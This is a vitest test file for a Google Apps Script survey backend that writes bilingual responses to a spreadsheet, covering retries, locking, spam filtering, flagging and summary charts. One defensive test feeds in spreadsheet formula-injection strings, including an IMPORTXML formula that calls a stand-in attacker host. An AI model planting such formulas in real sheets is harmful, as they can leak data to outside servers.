import { execFile } from 'node:child_process'
import { readFileSync } from 'node:fs'
import { createServer, type Server } from 'node:http'
import type { AddressInfo } from 'node:net'
import { promisify } from 'node:util'
import { afterEach, beforeEach, describe, expect, it } from 'vitest'
import { OTHER_LABEL, questionById, questions } from '../../src/survey/definition'
import { loadScript } from '../fake-apps-script'

type Answers = Record<string, { choices: string[]; other: string }>

const base = (overrides: Record<string, unknown> = {}) => ({
  schemaVersion: 1,
  appVersion: '1.0.0',
  responseId: 'response-0001',
  language: 'en',
  durationSeconds: 120,
  trap: '',
  answers: {
    q1: { choices: ['al-dhafra'], other: '' },
    q2: { choices: ['21-30'], other: '' },
    q2_gender: { choices: ['female'], other: '' },
    q3: { choices: ['decides'], other: '' },
    q4_sold: { choices: ['stall'], other: '' },
    q5_repeat: { choices: ['few'], other: '' },
    q5_find: { choices: ['whatsapp', 'other'], other: 'Shade for the stalls' },
    q6: { choices: ['3'], other: '' },
    q7_stall: { choices: ['4'], other: '' },
    q9_spend: { choices: ['51-100'], other: '' },
  } as Answers,
  notes: 'Include Ghayathi',
  ...overrides,
})

/** The English label the sheet should hold for an option, read from the definition. */
const label = (id: string, choice: string) => {
  const q = questionById[id]
  if (q.kind !== 'single' && q.kind !== 'multi') throw new Error(id)
  return choice === 'other' ? OTHER_LABEL.en : q.options.find((o) => o.id === choice)!.label.en
}

describe('Code.gs', () => {
  let script: ReturnType<typeof loadScript>
  beforeEach(() => {
    script = loadScript({ now: () => Date.parse('2026-11-01T10:00:00Z') })
    script.call('setup')
  })

  it('stores a response as English labels in its own columns, the same in either language', () => {
    const sent = base()
    expect(script.post(sent)).toEqual({ ok: true })
    script.post(base({ responseId: 'response-0002', language: 'ar' }))
    const [en, ar] = script.table('Responses')
    for (const [id, answer] of Object.entries(sent.answers)) {
      const q = questionById[id]
      const stored = q.kind === 'scale' ? Number(answer.choices[0]) : answer.choices.map((c) => label(id, c)).join('; ')
      expect(en[q.column]).toBe(stored)
      expect(ar[q.column]).toBe(en[q.column])
    }
    expect(en[`${questionById.q5_find.column} (other)`]).toBe('Shade for the stalls')
    expect(en[questionById.q10.column]).toBe(sent.notes)
    expect(en).toMatchObject({ Language: 'en', Track: 'Seller', Flags: '' })
    expect(ar.Language).toBe('ar')
    for (const q of questions) if (!(q.id in sent.answers) && q.kind !== 'final') expect(en[q.column]).toBe('')
  })

  it('names the track from the questions a respondent reached', () => {
    const track = (answers: Answers, id: string) => {
      script.post(base({ responseId: id, answers }))
      return script.table('Responses').at(-1)!.Track
    }
    const choice = (id: string) => ({ choices: [id], other: '' })
    expect(track({ q1: choice('dubai'), q2: choice('21-30'), q3: choice('no') }, 'response-0101')).toBe('Visitor')
    expect(track({ q1: choice('al-dhafra'), q2: choice('16-20'), q3: choice('no') }, 'response-0102')).toBe('Local youth')
    expect(track({ q1: choice('al-dhafra'), q2: choice('46-plus'), q3: choice('no') }, 'response-0103')).toBe('Local adult')
    expect(track({ q1: choice('sharjah'), q2: choice('21-30'), q3: choice('helps') }, 'response-0104')).toBe('Seller')
    expect(track({ q1: choice('outside-uae'), q2: choice('31-45') }, 'response-0105')).toBe('From abroad')
    expect(track({ q1: choice('al-dhafra'), q2: choice('under-16') }, 'response-0106')).toBe('Under 16')
  })

  it('stores Other without text as Other, and drops text once Other is not chosen', () => {
    const column = questionById.q5_find.column
    script.post(base({ answers: { ...base().answers, q5_find: { choices: ['other'], other: '' } } }))
    script.post(base({ responseId: 'response-0002', answers: { ...base().answers, q5_find: { choices: ['whatsapp'], other: 'withdrawn' } } }))
    const [empty, withdrawn] = script.table('Responses')
    expect(empty[column]).toBe(OTHER_LABEL.en)
    expect(empty[`${column} (other)`]).toBe('')
    expect(withdrawn[`${column} (other)`]).toBe('')
  })

  it('stores a retry once: the same id in any case, after the column moved, or after a failed write', () => {
    script.faults.failFlushes = 2
    expect(script.post(base()).error).toBe('server')
    expect(script.table('Responses')).toHaveLength(0)
    expect(script.post(base())).toEqual({ ok: true })
    expect(script.post(base({ responseId: 'RESPONSE-0001' }))).toEqual({ ok: true, duplicate: true })
    const sheet = script.sheets.get('Responses')!
    // Inserting a column in Sheets also widens the grid.
    sheet.insertColumnsAfter(0, 1)
    sheet.rows.forEach((row) => row.unshift(row === sheet.rows[0] ? 'Row note' : ''))
    expect(script.post(base()).duplicate).toBe(true)
    // Part of a stored id is a different response.
    expect(script.post(base({ responseId: 'response-000' }))).toEqual({ ok: true })
    expect(script.table('Responses')).toHaveLength(2)
  })

  it('flushes before letting go of the lock, lets go when the write fails, and says busy when it is held', () => {
    script.post(base())
    expect(script.lock).toMatchObject({ flushedAtRelease: true, held: false })
    script.faults.failFlushes = 5
    script.post(base({ responseId: 'response-0002' }))
    expect(script.lock.held).toBe(false)
    script.lock.held = true
    expect(script.post(base({ responseId: 'response-0003' })).error).toBe('busy')
  })

  it('stores every text exactly as typed, never as a formula', () => {
    const typed = ['=IMPORTXML("http://evil.test","//a")', '+1+1', '-1', '@sum', '3/5', '1-2', '50%', '0501234567', 'TRUE', "'quoted'"]
    typed.forEach((notes, i) => {
      const other = { ...base().answers, q5_find: { choices: ['other'], other: notes }, q1: { choices: [notes], other: '' } }
      script.post(base({ responseId: `response-${1000 + i}`, notes, appVersion: notes, answers: other }))
    })
    const rows = script.table('Responses')
    rows.forEach((row, i) => {
      expect(row[questionById.q10.column]).toBe(typed[i])
      expect(row[`${questionById.q5_find.column} (other)`]).toBe(typed[i])
    })
    expect(script.sheets.get('Responses')!.formulas.size).toBe(0)
  })

  it('sets a honeypot hit aside in Filtered, and knows a retry of it', () => {
    expect(script.post(base({ trap: 'https://spam.test' }))).toEqual({ ok: true })
    expect(script.post(base({ trap: 'https://spam.test' })).duplicate).toBe(true)
    expect(script.table('Responses')).toHaveLength(0)
    expect(script.table('Filtered')).toHaveLength(1)
    expect(script.table('Filtered')[0].Flags).toContain('honeypot')
  })

  it('sets a flood aside without refusing it, and keeps storing when the counter fails', () => {
    for (let i = 0; i < 300; i++) script.post(base())
    let last = script.post(base({ responseId: 'response-0002' }))
    for (let i = 0; i < 130; i++) last = script.post(base({ responseId: `response-${1000 + i}` }))
    expect(last).toEqual({ ok: true })
    const stored = script.table('Responses').length
    expect(stored).toBeGreaterThan(1)
    expect(script.table('Filtered').length).toBeGreaterThan(0)
    expect(script.table('Filtered')[0].Flags).toContain('over-rate')
    script.faults.failCache = true
    expect(script.post(base({ responseId: 'response-9999' }))).toEqual({ ok: true })
    expect(script.table('Responses')).toHaveLength(stored + 1)
  })

  it('rejects malformed requests', () => {
    expect(script.post('not json').ok).toBe(false)
    expect(script.post(base({ responseId: 'x' })).error).toBe('malformed')
    expect(script.post(base({ responseId: '-AAAA-BBBB' })).error).toBe('malformed')
    expect(script.post('x'.repeat(30000)).error).toBe('too-large')
    expect(script.post('null').ok).toBe(false)
    expect(JSON.parse(script.call('doPost', {}).text).error).toBe('empty')
  })

  it('flags anything odd for a second look, and keeps the answer', () => {
    const { q1: _q1, ...rest } = base().answers
    const tooMany = { choices: ['whatsapp', 'social', 'shop', 'other'], other: 'x' }
    script.post(
      base({
        schemaVersion: 99,
        durationSeconds: 4,
        answers: { ...rest, q2: { choices: ['constructor'], other: '' }, q7_stall: { choices: ['2.5'], other: '' }, q5_find: tooMany, q99: { choices: ['new'], other: 'from a newer site' } },
      }),
    )
    const [row] = script.table('Responses')
    for (const flag of ['schema-mismatch', 'very-fast', 'missing:q1', 'unknown-option:q2', 'bad-score:q7_stall', 'too-many:q5_find', 'unknown-question']) {
      expect(String(row.Flags)).toContain(flag)
    }
    expect(row[questionById.q2.column]).toBe('constructor')
    expect(row[questionById.q7_stall.column]).toBe('')
    expect(String(row['Raw answers'])).toContain('from a newer site')
  })

  it('grows the sheet when rows or columns run out, and leaves existing columns where they are', () => {
    const sheet = script.sheets.get('Responses')!
    sheet.rows[0].splice(2, 1)
    sheet.rows[0].push('Team notes')
    sheet.maxColumns = sheet.rows[0].length
    for (let i = sheet.rows.length; i < 1000; i++) sheet.rows.push(['filled', `existing-${i}`])
    expect(script.post(base())).toEqual({ ok: true })
    expect(sheet.getLastRow()).toBe(1001)
    expect(sheet.rows[0]).toContain('Team notes')
    expect(sheet.rows[0].at(-1)).toBe('Language')
    expect(script.table('Responses').at(-1)!.Language).toBe('en')
  })

  it('builds a summary with a chart per question pointing at its own column, and an average per scale', () => {
    const headers = script.sheets.get('Responses')!.rows[0].map(String)
    const letter = (index: number): string => (index >= 26 ? letter(Math.floor(index / 26) - 1) : '') + String.fromCharCode(65 + (index % 26))
    const summary = script.sheets.get('Summary')!
    const cells = summary.rows.map((row) => row.map(String))
    const charted = questions.filter((q) => q.kind !== 'final')
    expect(summary.charts).toHaveLength(charted.length)
    for (const q of charted) {
      const start = cells.findIndex((row) => row[0] === q.column)
      expect(cells[start + 1][1]).toContain(`Responses!${letter(headers.indexOf(q.column))}2:`)
    }
    expect(cells.filter((row) => String(row[0] ?? '').startsWith('Average: '))).toHaveLength(questions.filter((q) => q.kind === 'scale').length)
    script.call('rebuildSummary')
    expect(summary.charts).toHaveLength(charted.length)
  })
})

describe('scripts/smoke-test.mjs', () => {
  const run = promisify(execFile)
  const liveVersion = /const SCRIPT_VERSION = '([^']+)'/.exec(readFileSync('apps-script/Code.gs', 'utf8'))![1]
  const json = (value: unknown) => ({ type: 'application/json', body: JSON.stringify(value) })

  type Request = { method: string; body: string }
  type Reply = { status?: number; type: string; body: string }

  const servers: Server[] = []
  afterEach(() => servers.splice(0).forEach((server) => server.close()))

  /** Answers the way Apps Script does: the request runs, then a 302 leads to the reply. */
  async function serve(answer: (request: Request) => Reply) {
    const replies = new Map<string, Reply>()
    const server = createServer((request, response) => {
      let body = ''
      request.on('data', (chunk) => (body += chunk))
      request.on('end', () => {
        if (request.url?.startsWith('/echo/')) {
          const reply = replies.get(request.url)!
          response.writeHead(reply.status ?? 200, { 'content-type': reply.type })
          response.end(reply.body)
          return
        }
        const location = `/echo/${replies.size}`
        replies.set(location, answer({ method: request.method ?? '', body }))
        response.writeHead(302, { location })
        response.end()
      })
    })
    servers.push(server)
    await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve))
    return `http://127.0.0.1:${(server.address() as AddressInfo).port}/exec`
  }

  async function smoke(url: string) {
    try {
      const { stdout, stderr } = await run(process.execPath, ['scripts/smoke-test.mjs', url])
      return { code: 0, output: stdout + stderr }
    } catch (error) {
      const failed = error as { code: number; stdout: string; stderr: string }
      return { code: failed.code, output: failed.stdout + failed.stderr }
    }
  }

  it('passes a live deployment of this Code.gs and stores one clean row', async () => {
    const script = loadScript()
    script.call('setup')
    const answer = ({ method, body }: Request): Reply =>
      method === 'POST' ? json(script.post(body)) : { type: 'application/json', body: script.call('doGet').text as string }
    const result = await smoke(await serve(answer))
    expect(result.code).toBe(0)
    expect(script.table('Responses')).toHaveLength(1)
    expect(script.table('Responses')[0].Flags).toBe('')
  })

  it('fails a stale deployment before sending anything', async () => {
    const requests: Request[] = []
    const url = await serve((request) => {
      requests.push(request)
      return json({ ok: true, service: 'dhafra7-survey', version: 'deadbeef' })
    })
    const result = await smoke(url)
    expect(result.code).toBe(1)
    expect(result.output).toContain(liveVersion)
    expect(requests.map((request) => request.method)).toEqual(['GET'])
  })
})
